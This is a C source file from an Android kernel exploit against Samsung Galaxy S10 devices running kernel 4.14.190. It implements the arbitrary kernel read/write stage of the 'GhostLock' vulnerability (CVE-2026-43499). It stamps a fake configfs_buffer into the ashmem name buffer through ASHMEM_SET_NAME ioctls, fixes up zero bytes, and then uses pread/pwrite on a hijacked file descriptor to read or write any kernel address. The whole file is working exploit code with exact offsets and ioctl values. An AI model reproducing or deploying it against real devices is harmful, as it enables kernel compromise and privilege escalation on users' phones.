#define _GNU_SOURCE
#include "util.h"
#include "koffsets.h"
#include <sys/ioctl.h>
#include <sys/uio.h>

/*
 * S10 GhostLock configfs-rw primitive (closed-binary-compatible layout).
 *
 * GhostLock (CVE-2026-43499) uses an ashmem
 * ASHMEM_SET_NAME ioctl to stamp a fake configfs_buffer into the ashmem
 * device name buffer, then pread/pwrite on the hijacked ashmem fd to make
 * configfs_read_file / configfs_write_bin_file touch an arbitrary kernel VA.
 *
 * This file implements only the name-blob encoding + read/write calls.
 * It is NOT the memory-corruption trigger. It is only useful after the
 * ashmem file->f_op has been hijacked to the fake configfs-capable fops.
 *
 * Layout used by all target builds (SM-G973U1 IXE1/IXJ1, SM-G973U, and
 * SM-G970U, 4.14.190), recovered from fn_cfg_rw (0x9630):
 *   struct (128 bytes, zero-initialized):
 *     +0x05  u64  page      = target - (ASHMEM_MAGIC - len)
 *     +0x3d  u32  needs/zero = 0
 *     +0x45  u64  bin_buffer = target
 *     +0x4d  u32  bin_buffer_size = len
 *   magic = 0x6d6873612f766564ULL ("dev/ashm" little-endian)
 *
 * ioctl: ASHMEM_SET_NAME (0x41007701) with 256-byte name buffer
 *   name[i] = max(blob[i], 1) for i in 0..127, name[128] = 0
 *   zero bytes fixed by re-issuing ioctl with NUL terminator at zero index
 *   (scanned high-to-low so later fixes do not disturb earlier ones).
 *
 * read:  pread(fd, buf, len, magic - len)
 * write: pwrite(fd, buf, len, 0)
 */

#define ASHMEM_MAGIC_DEVASHM UINT64_C(0x6d6873612f766564) /* "dev/ashm" */
#define ASHMEM_SET_NAME_IOCTL 0x41007701u
#define CFG_BLOB_LEN 128
#define CFG_NAME_LEN 256

static void put64le(uint8_t *p, uint64_t v) { memcpy(p, &v, 8); }
static void put32le(uint8_t *p, uint32_t v) { memcpy(p, &v, 4); }

void s10_cfg_build_blob(uint8_t blob[CFG_BLOB_LEN], uint64_t target, uint32_t len) {
    memset(blob, 0, CFG_BLOB_LEN);
    uint64_t page = target - (ASHMEM_MAGIC_DEVASHM - (uint64_t)len);
    put64le(blob + 0x05, page);      /* configfs_buffer.page */
    put32le(blob + 0x3d, 0);         /* needs_read_fill / cb_max_size slot (0) */
    put64le(blob + 0x45, target);    /* configfs_buffer.bin_buffer */
    put32le(blob + 0x4d, len);       /* configfs_buffer.bin_buffer_size */
}

void s10_cfg_encode_name(uint8_t name[CFG_NAME_LEN], const uint8_t blob[CFG_BLOB_LEN]) {
    memset(name, 0x41, CFG_NAME_LEN);
    for (int i = 0; i < CFG_BLOB_LEN; i++) {
        name[i] = blob[i] ? blob[i] : 1;
    }
    name[CFG_BLOB_LEN] = 0;
}

/*
 * Zero-byte fixup: for any struct byte that is actually 0, we must make the
 * kernel's copied name contain a real NUL at that index. We do this by
 * issuing ASHMEM_SET_NAME with the string truncated at that index.
 * Scan high-to-low so each fix leaves higher indices untouched in kernel
 * memory.
 */
static int s10_cfg_fixup_zeros(int fd, const uint8_t blob[CFG_BLOB_LEN]) {
    uint8_t name[CFG_NAME_LEN];
    for (int i = CFG_BLOB_LEN - 1; i >= 0; i--) {
        if (blob[i] != 0) continue;
        s10_cfg_encode_name(name, blob);
        name[i] = 0; /* terminate at zero-byte position */
        if (ioctl(fd, ASHMEM_SET_NAME_IOCTL, name) != 0) {
            return -errno;
        }
    }
    return 0;
}

int s10_cfg_install_name(int fd, uint64_t target, uint32_t len) {
    uint8_t blob[CFG_BLOB_LEN];
    uint8_t name[CFG_NAME_LEN];
    s10_cfg_build_blob(blob, target, len);
    s10_cfg_encode_name(name, blob);
    if (ioctl(fd, ASHMEM_SET_NAME_IOCTL, name) != 0) {
        return -errno;
    }
    return s10_cfg_fixup_zeros(fd, blob);
}

ssize_t s10_cfg_write_once(int fd, uint64_t target, const void *data, uint32_t len) {
    int r = s10_cfg_install_name(fd, target, len);
    if (r != 0) {
        errno = -r;
        return -1;
    }
    return pwrite(fd, data, len, 0);
}

ssize_t s10_cfg_read_once(int fd, uint64_t target, void *data, uint32_t len) {
    int r = s10_cfg_install_name(fd, target, len);
    if (r != 0) {
        errno = -r;
        return -1;
    }
    off_t pos = (off_t)(ASHMEM_MAGIC_DEVASHM - (uint64_t)len);
    return pread(fd, data, len, pos);
}

int s10_cfg_probe_encode(uint64_t target, uint32_t len) {
    uint8_t blob[CFG_BLOB_LEN];
    s10_cfg_build_blob(blob, target, len);

    /* Print the struct layout for offline comparison against fn_cfg_rw. */
    logx("[cfg] target=0x%016llx len=0x%x", (unsigned long long)target, len);
    logx("[cfg] blob+0x05 page=0x%016llx", (unsigned long long)(*(uint64_t *)(blob + 0x05)));
    logx("[cfg] blob+0x3d zero=0x%08x", *(uint32_t *)(blob + 0x3d));
    logx("[cfg] blob+0x45 target=0x%016llx", (unsigned long long)(*(uint64_t *)(blob + 0x45)));
    logx("[cfg] blob+0x4d len=0x%08x", *(uint32_t *)(blob + 0x4d));

    /* Show where zero bytes fall (these need fixup ioctls). */
    int zeros = 0;
    for (int i = 0; i < CFG_BLOB_LEN; i++) if (blob[i] == 0) zeros++;
    logx("[cfg] zero_bytes_in_blob=%d (each requires a fixup ioctl)", zeros);

    /* Sanity: page field must equal target - (magic-len) */
    uint64_t expect_page = target - (ASHMEM_MAGIC_DEVASHM - (uint64_t)len);
    uint64_t got_page = 0;
    memcpy(&got_page, blob + 0x05, 8);
    if (got_page != expect_page) {
        logx("[cfg] BAD page field");
        return -1;
    }
    /* Sanity: read pread offset is magic-len */
    uint64_t pread_off = ASHMEM_MAGIC_DEVASHM - (uint64_t)len;
    logx("[cfg] pread_offset=0x%016llx pwrite_offset=0", (unsigned long long)pread_off);
    return 0;
}
